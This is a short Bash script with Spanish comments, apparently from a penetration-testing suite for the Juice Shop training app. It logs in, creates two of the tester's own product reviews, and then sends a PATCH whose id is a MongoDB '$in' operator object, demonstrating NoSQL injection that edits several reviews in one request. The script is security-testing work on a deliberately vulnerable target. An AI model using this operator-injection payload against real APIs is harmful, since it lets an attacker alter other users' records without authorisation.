#!/usr/bin/env bash
# NoSQLi: un operador modifica varias reseñas a la vez (solo las propias)
source "$(dirname "$0")/lib.sh"
TA=$(sesion "$EMAIL_A" "$PASS_A" | token); M=wapt-$(date +%s)
for n in 1 2; do req -X PUT "$BASE/rest/products/1/reviews" -H "Authorization: Bearer $TA" -H "$J" -d "{\"message\":\"$M\",\"author\":\"$EMAIL_A\"}" >/dev/null; done
IDS=$(req "$BASE/rest/products/1/reviews" | jq -c --arg m "$M" '[.data[]|select(.message==$m)|._id]')
[ "$(jq length <<<"$IDS")" = 2 ] || { echo "No se localizaron las 2 reseñas propias"; exit 1; }
editar(){ req -X PATCH "$BASE/rest/products/reviews" -H "Authorization: Bearer $TA" -H "$J" -d "$(jq -n --argjson i "$1" --arg m "$M-editada" '{id:$i,message:$m}')" | jq .modified; }
echo "CONTROL id normal          -> modified=$(editar "$(jq '.[0]' <<<"$IDS")")"
echo "ATAQUE  id={\"\$in\":[a,b]}   -> modified=$(editar "$(jq -c '{"$in":.}' <<<"$IDS")")"
reto "NoSQL Manipulation"
